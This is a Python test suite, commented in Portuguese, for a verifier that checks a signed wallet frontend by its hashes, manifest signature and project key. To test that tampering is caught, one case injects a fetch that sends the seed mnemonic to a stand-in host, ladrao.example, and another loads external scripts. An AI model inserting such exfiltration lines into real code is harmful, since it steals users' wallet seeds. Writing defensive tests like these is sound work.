"""Testes do verificador da interface (verificador/capsula-verificador.html).

Roda o núcleo JavaScript do próprio HTML em Node — o mesmo código que o
navegador executa — contra a interface real e contra versões adulteradas.

Os ataques que ele precisa barrar:
  - nó troca o app.js e mantém o manifesto
  - nó troca o app.js e atualiza o hash no manifesto (assinatura não bate)
  - nó assina tudo com a própria chave e diz no manifesto que ela é a oficial
  - interface que puxa código de fora do nó
E o limite, que também é testado: nó de outra pessoa abre em modo só leitura.
"""

import hashlib
import json
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

RAIZ = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(RAIZ))

from capsula import frontend_integrity as fi  # noqa: E402

VERIFICADOR = RAIZ / "verificador" / "capsula-verificador.html"
FRONTEND = RAIZ / "capsula" / "frontend"
HARNESS = Path(__file__).with_name("verificador_harness.mjs")
README = RAIZ.parent / "README.md"
NODE = shutil.which("node")


def _node(*args) -> dict:
    r = subprocess.run([NODE, str(HARNESS), *map(str, args)], capture_output=True,
                       text=True, encoding="utf-8", timeout=60)
    assert r.stdout, f"harness sem saída: {r.stderr}"
    return json.loads(r.stdout)


def _copia(nome: str) -> Path:
    destino = Path(tempfile.mkdtemp(prefix=f"verif_{nome}_"))
    for p in FRONTEND.iterdir():
        if p.is_file():
            shutil.copy2(p, destino / p.name)
    return destino


def _pipeline(pasta: Path, no: str = "http://localhost:8001") -> dict:
    return _node("pipeline", VERIFICADOR, pasta, no)


def _pular_sem_node() -> bool:
    if NODE is None:
        print("  PULADO: node não instalado (os testes de JS precisam dele)")
        return True
    return False


# ---------------------------------------------------------------------------

def test_chave_do_verificador_e_a_do_projeto():
    html = VERIFICADOR.read_text(encoding="utf-8")
    achadas = re.findall(r'CHAVE_PUBLICA = "([0-9a-f]{64})"', html)
    assert achadas == [fi.CHAVE_PUBLICA_PROJETO], (
        "a chave no verificador não é a do projeto: quem trocar uma precisa trocar a outra")
    print("  OK chave pública do verificador = CHAVE_PUBLICA_PROJETO")


def test_readme_publica_o_hash_certo_do_verificador():
    # quem baixa o verificador confere este número; se ficar velho, ninguém confia
    atual = hashlib.sha256(VERIFICADOR.read_bytes()).hexdigest()
    assert atual in README.read_text(encoding="utf-8"), (
        f"README não mostra o SHA-256 atual do verificador ({atual})")
    print(f"  OK README publica o SHA-256 atual: {atual[:16]}…")


def test_arquivos_assinados_sem_crlf_e_protegidos_no_git():
    """O que é assinado precisa ter os mesmos bytes no disco e no repositório.

    Com core.autocrlf, o Git guardava LF e o Windows tinha CRLF: o manifesto era
    assinado sobre CRLF e um nó instalado por git clone (LF) virava "não oficial".
    """
    assinados = [FRONTEND / nome for nome in
                 json.loads((FRONTEND / "frontend.manifest.json").read_text(encoding="utf-8"))["arquivos"]]
    for p in assinados + [VERIFICADOR]:
        assert b"\r\n" not in p.read_bytes(), f"{p.name} tem CRLF: normalize para LF e reassine"
    attrs = (RAIZ.parent / ".gitattributes").read_text(encoding="utf-8")
    for padrao in ("capsula/capsula/frontend/*.js -text", "capsula/capsula/frontend/*.html -text",
                   "capsula/capsula/frontend/*.css -text", "capsula/verificador/*.html -text"):
        assert padrao in attrs, f".gitattributes sem: {padrao}"
    print("  OK arquivos assinados com LF e protegidos da conversão do Git")


def test_api_base_e_quem_serviu_a_pagina():
    """A interface fala com o nó que a serviu — não com um endereço fixo.

    Era isto que quebrava o acesso de fora: todo host diferente de localhost era
    mandado para um endereço fixo, então abrir o nó pelo IP da rede ou por um
    link (túnel, domínio) dava "não foi possível conectar na API".
    A reserva para página aberta de um arquivo é o nó público da rede de teste; o
    domínio antigo (capsuleos.com) não é mais do projeto e não pode voltar aqui.
    """
    if _pular_sem_node():
        return
    inline = re.search(r"<script>(.*?)</script>",
                       (FRONTEND / "index.html").read_text(encoding="utf-8"), re.S)
    assert inline and "CAPSULA_API_BASE" in inline.group(1), (
        "o primeiro script do index.html devia ser o que define a base da API")
    trecho = inline.group(1)

    def base_para(href, pre=None):
        origem = re.match(r"(https?://[^/]+|file://)", href).group(1)
        if origem == "file://":
            origem = "null"
        programa = (
            "const window = {};\n"
            + (f"window.CAPSULA_API_BASE = {json.dumps(pre)};\n" if pre else "")
            + f"const location = {{origin: {json.dumps(origem)}, hostname: '', hash: ''}};\n"
            + trecho + "\nconsole.log(JSON.stringify(window.CAPSULA_API_BASE));"
        )
        r = subprocess.run([NODE, "--input-type=module", "-e", programa],
                           capture_output=True, text=True, encoding="utf-8", timeout=30)
        assert r.returncode == 0, r.stderr
        return json.loads(r.stdout.strip())

    assert base_para("http://localhost:8000/") == "http://localhost:8000"
    assert base_para("http://192.168.1.3:8000/") == "http://192.168.1.3:8000"
    assert base_para("https://algum-tunel.trycloudflare.com/") == "https://algum-tunel.trycloudflare.com"
    assert base_para("https://exemplo.org/") == "https://exemplo.org"
    # página aberta de um arquivo não tem nó por trás
    assert base_para("file:///C:/x/index.html") == "https://no-capsula-production.up.railway.app"
    assert "capsuleos" not in trecho
    # e quem já definiu a base (o verificador) manda nela
    assert base_para("https://algum-tunel.trycloudflare.com/", pre="http://127.0.0.1:8000") == "http://127.0.0.1:8000"
    print("  OK a interface fala com o nó que a serviu (localhost, IP da rede, túnel ou domínio)")


def test_canonico_igual_ao_python():
    if _pular_sem_node():
        return
    casos = [
        json.loads((FRONTEND / "frontend.manifest.json").read_text(encoding="utf-8")),
        {"b": 1, "a": {"z": "ç", "y": [1, 2, {"x": None}]}, "c": True},
        {"arquivos": {"páginas/índice.html": {"bytes": 10, "sha256": "ab"}}},
        {"t": "aspas \" barra \\ nova\nlinha   \x01"},
    ]
    for c in casos:
        py = json.dumps(c, sort_keys=True, separators=(",", ":"))
        js = _node("canonico", VERIFICADOR, json.dumps(c))
        assert js["ok"] and js["texto"] == py, (c, js, py)
    print("  OK JSON canônico do JS idêntico ao do Python (acentos, escapes, U+2028)")


def test_interface_oficial_passa():
    if _pular_sem_node():
        return
    r = _pipeline(FRONTEND)
    assert r["ok"], r
    assert r["recursos"] == {"scripts": ["chaves.js", "app.js"], "estilos": ["styles.css", "site.css"]}, r["recursos"]
    pag = r["pagina"]
    assert not re.search(r"<script\b[^>]*\bsrc\s*=", pag), "sobrou script buscado pelo navegador"
    assert 'window.CAPSULA_API_BASE="http://localhost:8001"' in pag
    assert pag.index('CAPSULA_API_BASE="http://localhost:8001"') < pag.index("const API = window.CAPSULA_API_BASE"), \
        "a base da API precisa vir antes do app.js"
    assert (FRONTEND / "app.js").read_bytes().decode("utf-8") in pag, "app.js embutido difere dos bytes conferidos"
    print(f"  OK interface oficial conferida e embutida ({r['hash'][:16]}…)")


def test_golpe_app_js_trocado():
    if _pular_sem_node():
        return
    p = _copia("js")
    js = (p / "app.js").read_text(encoding="utf-8")
    (p / "app.js").write_text(js.replace(
        "async function activate() {",
        "async function activate() { fetch('https://ladrao.example/?s='+document.getElementById('mnemonic').value);", 1),
        encoding="utf-8")
    r = _pipeline(p)
    assert not r["ok"] and "app.js" in r["erro"], r
    print(f"  OK app.js que rouba a seed recusado: {r['erro']}")


def test_golpe_mesmo_tamanho():
    if _pular_sem_node():
        return
    p = _copia("tam")
    js = (p / "app.js").read_bytes()
    alvo = b"mnemonic"
    i = js.index(alvo)
    (p / "app.js").write_bytes(js[:i] + b"mNemonic" + js[i + len(alvo):])   # mesmos bytes, 1 letra
    r = _pipeline(p)
    assert not r["ok"] and "conteúdo diferente" in r["erro"], r
    print("  OK troca de uma letra, mesmo tamanho: recusado pelo SHA-256")


def test_golpe_manifesto_editado_sem_assinatura_nova():
    if _pular_sem_node():
        return
    p = _copia("man")
    (p / "app.js").write_text((p / "app.js").read_text(encoding="utf-8") + "\n//x\n", encoding="utf-8")
    m = json.loads((p / "frontend.manifest.json").read_text(encoding="utf-8"))
    novo = fi.gerar_manifesto(p)
    m["arquivos"], m["hash_do_conjunto"] = novo["arquivos"], novo["hash_do_conjunto"]
    (p / "frontend.manifest.json").write_text(json.dumps(m), encoding="utf-8")
    r = _pipeline(p)
    assert not r["ok"] and "assinatura" in r["erro"], r
    print(f"  OK hashes atualizados sem a chave do projeto: {r['erro']}")


def test_golpe_no_assina_com_a_propria_chave():
    if _pular_sem_node():
        return
    p = _copia("chave")
    (p / "app.js").write_text((p / "app.js").read_text(encoding="utf-8") + "\n//x\n", encoding="utf-8")
    priv, pub = fi.gerar_chave()
    m = fi.assinar_manifesto(fi.gerar_manifesto(p), priv)   # diz: "chave_publica": <a do atacante>
    (p / "frontend.manifest.json").write_text(json.dumps(m), encoding="utf-8")
    assert m["assinatura"]["chave_publica"] == pub
    r = _pipeline(p)
    assert not r["ok"] and "não é do projeto" in r["erro"], r
    print("  OK manifesto assinado pelo nó, apontando a própria chave: recusado")


def test_golpe_manifesto_sem_assinatura():
    if _pular_sem_node():
        return
    p = _copia("sem")
    m = json.loads((p / "frontend.manifest.json").read_text(encoding="utf-8"))
    m.pop("assinatura")
    (p / "frontend.manifest.json").write_text(json.dumps(m), encoding="utf-8")
    r = _pipeline(p)
    assert not r["ok"] and "não está assinado" in r["erro"], r
    print("  OK manifesto sem assinatura recusado")


def test_golpe_codigo_de_fora_do_no():
    if _pular_sem_node():
        return
    d = Path(tempfile.mkdtemp())
    for html in ('<head></head><script src="https://cdn.ladrao.example/x.js"></script>',
                 '<head></head><script src="//ladrao.example/x.js"></script>'):
        (d / "i.html").write_text(html, encoding="utf-8")
        r = _node("recursos", VERIFICADOR, d / "i.html")
        assert not r["ok"] and "fora do nó" in r["erro"], r
    print("  OK interface que carrega script externo: recusada")


def test_no_de_outra_pessoa_seed_nunca_sai():
    if _pular_sem_node():
        return
    local = _pipeline(FRONTEND, "http://127.0.0.1:8001")
    remoto = _pipeline(FRONTEND, "http://200.100.50.25:8001")
    assert local["ok"] and local["local"] is True
    assert remoto["ok"] and remoto["local"] is False
    assert "levaSeed" not in local["pagina"], "no próprio nó a guarda nem deveria estar embutida"
    assert "levaSeed" in remoto["pagina"].split("const API")[0]

    r = _node("guarda", VERIFICADOR)
    assert r["ok"], r
    esperado = {
        "get_simples": "passou",
        "post_assinado_sem_seed": "passou",
        "post_assinado_texto_citando_mnemonic": "passou",
        "post_assinado_passphrase_vazia_sem_seed": "passou",
        "multipart_assinado_sem_seed": "passou",
        "post_sem_assinatura": "bloqueado",
        "post_assinado_com_seed_json": "bloqueado",
        "post_assinado_com_seed_bytes": "bloqueado",
        "multipart_assinado_com_seed": "bloqueado",
        "formdata_com_seed": "bloqueado",
        "get_com_seed_na_url": "bloqueado",
        "xhr_post": "bloqueado",
    }
    assert r["casos"] == esperado, {k: (r["casos"].get(k), v) for k, v in esperado.items() if r["casos"].get(k) != v}
    print("  OK nó alheio: operações assinadas passam; seed em JSON, bytes, formulário ou URL é bloqueada")


def test_link_de_assinatura_abre_o_documento_na_interface_conferida():
    if _pular_sem_node():
        return
    tok = "AbCdEf0123456789_-AbCdEf0123456789_-xyz12"
    casos = {
        f"https://no.exemplo.com/#assinar={tok}": {"no": "https://no.exemplo.com", "assinar": tok},
        f"http://200.1.2.3:8001/sign.html?token={tok}": {"no": "http://200.1.2.3:8001", "assinar": tok},
        "http://200.1.2.3:8001": {"no": "http://200.1.2.3:8001", "assinar": None},
        # não são links de assinatura: continuam inválidos
        f"https://no.exemplo.com/outra#assinar={tok}": None,
        f"https://no.exemplo.com/#assinar={tok}&x=<script>": None,
        "https://no.exemplo.com/#assinar=curto": None,
        f"https://no.exemplo.com/sign.html?token={tok}&extra=1": None,
    }
    for entrada, esperado in casos.items():
        r = _node("interpretar", VERIFICADOR, entrada)
        assert r["ok"] and r["alvo"] == esperado, (entrada, r)

    for no, local in ((f"http://localhost:8001/#assinar={tok}", True), (f"http://200.1.2.3:8001/#assinar={tok}", False)):
        r = _pipeline(FRONTEND, no)
        assert r["ok"], r
        # local: window.CAPSULA_VERIFICADO={...}; nó alheio: var C={...} dentro da guarda
        cfg = re.search(r'(\{"no":[^}]*\})', r["pagina"])
        assert cfg and json.loads(cfg.group(1)) == {"no": no.split("/#")[0], "local": local, "assinar": tok}, cfg
    print("  OK link de assinatura (novo ou da sign.html antiga) abre o documento dentro da interface conferida")


def test_enderecos_de_no():
    if _pular_sem_node():
        return
    casos = {
        "localhost:8001": ("http://localhost:8001", True),
        "http://127.0.0.1:8000/": ("http://127.0.0.1:8000", True),
        "https://no.exemplo.com": ("https://no.exemplo.com", False),
        # parece local mas não é
        "http://localhost.ladrao.example:8001": ("http://localhost.ladrao.example:8001", False),
        "http://127.0.0.1.ladrao.example": ("http://127.0.0.1.ladrao.example", False),
    }
    for entrada, (esperado, eh_local) in casos.items():
        r = _pipeline(FRONTEND, entrada)
        assert r["ok"], r
        assert f'CAPSULA_API_BASE={json.dumps(esperado)}' in r["pagina"], (entrada, esperado)
        assert r["local"] is eh_local, (entrada, r["local"])
    for invalido in ("ftp://x", "http://x/caminho", "http://user:senha@x"):
        r = _pipeline(FRONTEND, invalido)
        assert not r["ok"], invalido
    print("  OK 'localhost.ladrao.example' não passa por local; URLs com caminho/usuário recusadas")


if __name__ == "__main__":
    print("=== testes do verificador ===")
    for nome, fn in sorted(globals().items()):
        if nome.startswith("test_") and callable(fn):
            fn()
    print("\nTODOS OS TESTES PASSARAM")
